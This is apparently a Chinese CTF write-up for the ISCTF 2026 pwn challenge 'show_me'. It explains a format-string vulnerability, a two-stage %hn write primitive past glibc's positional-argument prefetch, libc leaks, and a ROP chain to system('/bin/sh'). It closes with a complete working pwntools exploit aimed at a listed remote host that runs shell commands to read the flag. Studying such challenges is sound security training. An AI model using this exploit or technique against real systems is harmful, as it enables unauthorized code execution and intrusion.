# ISCTF 2026 — Pwn「show_me」Writeup

## Flag

```
ISCTF{144546445fe1bd465092f5a382cf3d79}
```

✅ 远端 `110.42.47.164:28243` 打出来的真 flag。

远端回显：

```
===PWN===
uid=10001(ctfrun) gid=10001(ctfrun) groups=10001(ctfrun)
cat: /flag: No such file or directory
cat: /flag.txt: No such file or directory
ISCTF{144546445fe1bd465092f5a382cf3d79}
```

flag 放在容器的工作目录（相对路径 `flag`），不是 `/flag`。这一点坑了挺久——`/flag`、`/flag.txt`、`/home/ctf/flag`、`/app/flag` 全是 `No such file or directory`。

## 一、程序结构

`pwn`：PIE + Full RELRO + Canary + NX，libc 2.35-0ubuntu3.11（附件自带 `libc.so.6` + `ld-linux-x86-64.so.2`，`interp` 是相对路径 `./ld-linux-x86-64.so.2`，必须同目录跑）。

菜单四选一（`main` @0x1658）：

| 选项 | 函数 | 行为 |
|---|---|---|
| 1 | `add` @0x1338 | `scanf("%d")` 读 size → 找 `list[]` 第一个空槽 → `malloc(size)` → `read(0, list[i], size)` |
| 2 | `delete` @0x14f4 | `read_num()` 读 idx → `free(list[idx])` → `list[idx]=0` |
| 3 | `show` @0x158e | `scanf("%d")` 读 idx → `printf(list[idx])` ← **格式化字符串** |
| 4 | `exit` | `call exit@plt` |

`list` @0x4060，256 字节 = 32 个 8 字节槽。

## 二、漏洞面排查：为什么只能打格式化字符串

逐个把看似像漏洞的地方掐掉，最后只剩 `show` 的 fmt。

### 1. `read_num` 没有负长度溢出

```
14a7: mov eax,DWORD PTR [rbp-0x20]   ; 第一次 read(0, rbp-0x20, 8)
14aa: cmp eax,0x10
14ad: jbe 14b4                       ; ← jbe 是无符号比较
14af: mov eax,0x10
14b8: mov edx,eax
14be: call read@plt                  ; read(0, rbp-0x18, eax)
```

发 `p32(0xffffffff)` 想让它变成超大长度是行不通的：`jbe` 按无符号比较，`0xffffffff > 0x10` 成立，直接夹成 `0x10`。实测发 `p32(0xffffffff)+b'XXXX'` 之后进程 `BrokenPipe`/`EOF`，这条路彻底否掉。

顺带记下 `read_num` 的协议：先发 8 字节（前 4 字节小端整数当长度提示，后 4 字节是数字串开头），`atoi` 从 `rbp-0x18` 起读，也就是那 8 字节的后半 + 第二次 read 的内容。

### 2. `add` 没有堆溢出

`read` 的长度恒等于 `malloc` 的大小，一个字节都不多。`size` 传负数时 `cdqe` 会变成巨大 `size_t`，`malloc` 返回 NULL 然后 `exit(0)`。

### 3. Full RELRO 封死 GOT

`.rela.plt` 全部落在 `GNU_RELRO`（0x3d70 起 0x290）里面：`free` 0x3f88、`puts` 0x3f90、`__stack_chk_fail` 0x3f98、`printf` 0x3fa0、`read` 0x3fa8、`malloc` 0x3fb0、`setvbuf` 0x3fb8、`atoi` 0x3fc0、`__isoc99_scanf` 0x3fc8、`exit` 0x3fd0。GOT 劫持不可行。

`fini_array` 同样在 RELRO 内。

### 4. 剩下的只有 `printf(list[idx])`

`show` 里 `idx` 没有任何上下界检查，`printf` 的格式串来自堆上的 note 内容。所以：

- **泄漏**：直接 `%p` 扫参数表；
- **写**：`%n` 系列。

## 三、泄漏：一次 `show` 拿到全部地址

```python
add(b'%p.'*200+b'\x00')     # 长度必须精确等于 size，否则 read 阻塞
raw = show(0)
```

解析时务必注意：`show` 回显前面可能带提示符 `> `，`raw.split('.')` 后第一段会变成 `b'> (nil)'`，`int(s,16)` 直接炸。要先 `replace(b'\n',b'')`、再循环剥掉前缀 `> `，最后逐段 `try/except`。

**最快的错位指示器**：算出来的 `libc_base` 不再 4 KB 对齐（`libc&0xfff != 0`）。一开始就是因为索引错位一位，连续打印 `bad libc`。

下标记法：`vals[i]` 对应 printf 参数 `arg(i+1)`（`%1$p` 打在 `vals[0]` 上）。实测（多次运行一致）：

| 槽 | 含义 | 公式 |
|---|---|---|
| `vals[6]` | canary（低字节 00） | — |
| `vals[7]` | `main` 的 rbp | `main_rbp = vals[7]` |
| `vals[8]` | `show` 自己的返回地址 | `PIE = vals[8] - 0x16e7` |
| `vals[12]` | `__libc_start_main+0x118`（`main` 的返回地址） | `libc = vals[12] - 0x29d90` |

关键栈布局（gdb 断在 `show+0x9f` = `0x162d`，也就是 `call printf` 前）：

```
show_rsp = main_rbp - 0x30
show_rbp = main_rbp - 0x20
RET      = main_rbp - 0x18      ← show 的返回地址槽
saved_rbp= main_rbp - 0x20
argN 的地址 = show_rsp + (N-6)*8
```

## 四、写原语：必须跨两次 printf

### 坑 1：`printf_positional` 会预取参数

一开始想在一次 `printf` 里"先用 `%17$hn` 改槽指针、再用 `%46$hhn` 通过它写值"，结果发现写不到。

原因在 glibc：`printf_positional` 开头就把所有带 `$` 的参数按类型从 `va_list` 里一次性读进 `args_type`/`args_value` 数组，后面每个 `%P$` 用的都是这份**拷贝**，不会回读栈。

实测证据：`%17$hn[%46$p]X` 一次调用里 `%46$p` 仍然打印旧值 `0x7ffc791e64d4`；拆成两次调用后，`%46$p` 打印出改过的 `0x7ffce1fb0000`。

所以写原语必须是**跨 printf 调用的两阶段**：

- 阶段 1：`%<lo>c%S$hn` 把某个栈槽指针的**低 16 位**改成目标地址；
- 阶段 2：另一次 printf 用 `%Q$hn` 经该指针写 2 字节。

### 坑 2：`%hn` 只能改低 16 位 → 必须同 64KB 窗口

阶段 1 只改低 2 字节，高 48 位保持原值。所以目标地址必须和槽原值处在同一个 64 KB 窗口（`addr>>16` 相同）。

`main_rbp` 的低 16 位每轮随机，`arg46`（`main_rbp+0x11a4`）和 `RET`（`main_rbp-0x18`）经常跨窗口 —— 所以必须**动态搜索**可用的 `(slot Q, setter P)` 对，某个地址找不到就重连，不能硬编码。

### setter 映射的构建

`argN` 的值如果恰好等于某个槽的地址，它就是那个槽的 setter：

```python
show_rsp = main_rbp - 0x30
cand = {}
for N in range(6, len(vals)+1):
    v = vals[N-1]
    off = v - show_rsp
    if off >= 0 and off % 8 == 0:
        M = off//8 + 6          # 这个地址对应的参数编号
        if 6 <= M and M != N:
            cand.setdefault(M, []).append(N)
```

实测某一轮：`{12:[8], 45:[44], 46:[40], 47:[17,20], 49:[34]}`。每次运行都变，所以要动态取。

### 最终写原语

```python
def pick(A):
    for Q in sorted(cand):
        if Q-1 >= len(vals): continue
        if (vals[Q-1] >> 16) == (A >> 16):
            return Q, cand[Q][0]
    return None                  # 这个地址本轮不可写 → 重连

def setptr(Q, S, lo):            # 阶段1
    v = 0x10000 if lo == 0 else lo
    add(b'%' + str(v).encode() + b'c%' + str(S).encode() + b'$hn\x00')
    show(0); delete0()

def wr(A, val):                  # 阶段2
    Q, S = pick(A)
    setptr(Q, S, A & 0xffff)
    v = 0x10000 if val == 0 else val
    add(b'%' + str(v).encode() + b'c%' + str(Q).encode() + b'$hn\x00')
    show(0); delete0()
```

每条写都要 `add → show(0) → delete(0)` 三步，缺一不可：不 `show` 的话 `printf` 根本没执行（曾经因为这个"写入成功"了半天，其实一个字节都没写进去）；不 `delete` 的话 `list` 32 个槽会被占满。

`delete0` 的协议：`send(p32(0x10)+b'AAAA'+b'0\n')`。

## 五、打哪里：`show` 的返回地址，不是 `main` 的

### 坑 3：`main` 永不返回

`main` 反汇编 0x1658–0x16f8 里，`choice==4` 走 `call exit@plt`（0x16e9/0x16ee），所有其它分支最后都是 `jmp 167d` 回菜单 —— **没有任何正常 `ret` 路径**。所以把链写到 `main` 的返回地址（`main_rbp+8`）毫无意义。

### 坑 4：低地址区会被 printf 自己的栈帧冲掉

试过把链写到 `main_rbp-0x300` 做 pivot，结果每次 `printf` 都把新栈帧压在那片区域，链被反复覆盖，最后超时。

唯一安全区是 `RET` 往上（`main_rbp-0x18` 起）：`main` 的栈帧在 `show`/`printf` 期间不会被复用。

### 坑 5：栈对齐

`system` 内部有 `movaps`，要求 16 字节对齐。`show` 的 `leave` 会把 `rsp` 设成 `main_rbp+8`，`main_rbp` 8 字节对齐 → `rsp ≡ 8 (mod 16)`，所以链首要放一个 `ret` 做对齐垫片。

### 最终链

```python
RET  = main_rbp - 0x18
base = main_rbp + 8          # show 的 leave 之后 rsp 落点

chain = [
    libc + 0x29139,          # ret（栈对齐垫片）
    libc + 0x2a3e5,          # pop rdi ; ret
    libc + 0x1d8678,         # "/bin/sh"
    libc + 0x50d70,          # system
]
blob = b''.join(p64(x) for x in chain)

for i in range(0, len(blob), 2):
    wr(base + i, u16(blob[i:i+2]))

wr(RET, (pie + 0x1656) & 0xffff)     # show 的 ret → leave ; ret
```

`PIE+0x1656` 是 `show` 结尾的 epilogue `leave; ret`。跳进去时 `rbp` 已被 `show` 恢复成 `main_rbp`，于是 `leave` 把 `rsp` 设到 `main_rbp+8`，`ret` 开始走我们刚写好的链。

## 六、收发：必须起 drain 线程

`%<N>c` 最多会输出 65536 个字符。没人读的话管道直接灌死，进程卡在 `write` 上，后面所有交互全超时（曾经以为是"写失败"，实际是输出堵住了）。

做法：起一个线程持续 `io.recv(65536, timeout=0.25)` 把数据收进 `SINK`，所有 `recvuntil` 改成在 `b''.join(SINK)` 上轮询。

**坑 6**：`remote` 对象没有 `.poll()`。drain 线程里写 `if io.poll() is not None: break` 会抛 `AttributeError: 'remote' object has no attribute 'poll'`，线程直接死掉，然后远程每一步都变成 `RuntimeError('show timeout')` —— 这个错误信息极具误导性，看起来像网络/时序问题，其实是本地线程挂了。远程版必须改用 `STOP` 标志位 + 捕获 `EOFError`。

## 七、完整 exp

```python
from pwn import *
import threading, time

context.log_level = 'error'
HOST, PORT = '110.42.47.164', 28243
SINK, STOP = [], [False]

def mk():
    io = remote(HOST, PORT, timeout=25)
    SINK.clear(); STOP[0] = False
    def drain():
        while not STOP[0]:
            try:
                d = io.recv(65536, timeout=0.25)
                if d: SINK.append(d)
            except Exception:
                break
    threading.Thread(target=drain, daemon=True).start()
    time.sleep(0.35)
    return io

buf  = lambda: b''.join(SINK)
def sync(w=0.16):
    time.sleep(w); return buf()

def add(io, data, d=0.2):
    io.sendline(b'1');        sync(0.04)
    io.sendline(str(len(data)).encode()); sync(0.04)
    io.send(data);            sync(d)

def show(io, idx=0, d=0.32):
    io.sendline(b'3');        sync(0.04)
    io.sendline(str(idx).encode()); sync(d)
    return buf()

def dele(io):
    io.sendline(b'2');        sync(0.04)
    io.send(p32(0x10)+b'AAAA'+b'0\n'); sync(0.1)

def attempt(k):
    io = mk()
    add(io, b'%p.'*200 + b'\x00', 0.4)
    raw = show(io, 0, 0.6).replace(b'\n', b'')
    while raw.startswith(b'> '): raw = raw[2:]
    vals = []
    for s in raw.split(b'.'):
        try: vals.append(int(s, 16))
        except Exception: vals.append(0)
    dele(io)
    if len(vals) < 60 or (vals[12]-0x29d90) & 0xfff:
        STOP[0] = True; io.close(); return None

    rbp   = vals[7]
    libc  = vals[12] - 0x29d90
    pie   = vals[8]  - 0x16e7
    show_rsp = rbp - 0x30
    RET   = rbp - 0x18
    base  = rbp + 8

    cand = {}
    for N in range(6, len(vals)+1):
        off = vals[N-1] - show_rsp
        if off >= 0 and off % 8 == 0:
            M = off//8 + 6
            if 6 <= M <= len(vals)+64 and M != N:
                cand.setdefault(M, []).append(N)

    def pick(A):
        for Q in sorted(cand):
            if Q-1 >= len(vals): continue
            if (vals[Q-1] >> 16) == (A >> 16):
                return Q, cand[Q][0]
        return None

    chain = [libc+0x29139, libc+0x2a3e5, libc+0x1d8678, libc+0x50d70]
    blob  = b''.join(p64(x) for x in chain)
    addrs = [base+i for i in range(0, len(blob), 2)] + [RET]
    if any(pick(a) is None for a in addrs):
        STOP[0] = True; io.close(); return None     # 本轮窗口不配合，重连

    def setptr(Q, S, lo):
        v = 0x10000 if lo == 0 else lo
        add(io, b'%'+str(v).encode()+b'c%'+str(S).encode()+b'$hn\x00')
        show(io); dele(io)

    def wr(A, val):
        Q, S = pick(A)
        setptr(Q, S, A & 0xffff)
        v = 0x10000 if val == 0 else val
        add(io, b'%'+str(v).encode()+b'c%'+str(Q).encode()+b'$hn\x00')
        show(io); dele(io)

    for i in range(0, len(blob), 2):
        wr(base+i, u16(blob[i:i+2]))
    wr(RET, (pie + 0x1656) & 0xffff)

    sync(1.2)
    io.sendline(b'echo ===PWN===; id; cat /flag; cat /flag.txt; cat flag 2>/dev/null; exit')
    time.sleep(1.5)
    out = buf()
    STOP[0] = True
    try: io.close()
    except Exception: pass
    return out

for k in range(12):
    try:
        out = attempt(k)
        if out and b'===' in out:
            print(out[-800:].decode('utf-8', 'replace')); break
    except Exception as e:
        print('a%d EXC %r' % (k, e))
```

## 八、要点

1. **`printf_positional` 预取参数** —— glibc 的带位置参数格式化会在开头把所有 `$` 参数拷进内部数组，同一次调用里"改指针→经指针写"永远不生效。任何 fmt 两级写都必须拆成两次调用。
2. **`%hn` 只写 2 字节** —— 改指针只改低 16 位，高 48 位不动，所以目标和槽值必须同 64 KB 窗口。要么动态搜槽，要么重连碰运气，别硬编码。
3. **`main` 没有 `ret`** —— 菜单式程序里 `main` 走 `exit()` 结束是很常见的写法，打返回地址要挑真正会 `ret` 的那个函数。
4. **`remote` 没有 `.poll()`** —— pwntools 的 `remote` 和 `process` 接口不完全一致，线程里用 `poll()` 做退出判断在远程会静默杀死线程，症状表现为一堆无关的超时。
5. **`%<N>c` 的输出量必须先 drain 掉** —— 否则管道堵塞，看起来像"漏洞不生效"。
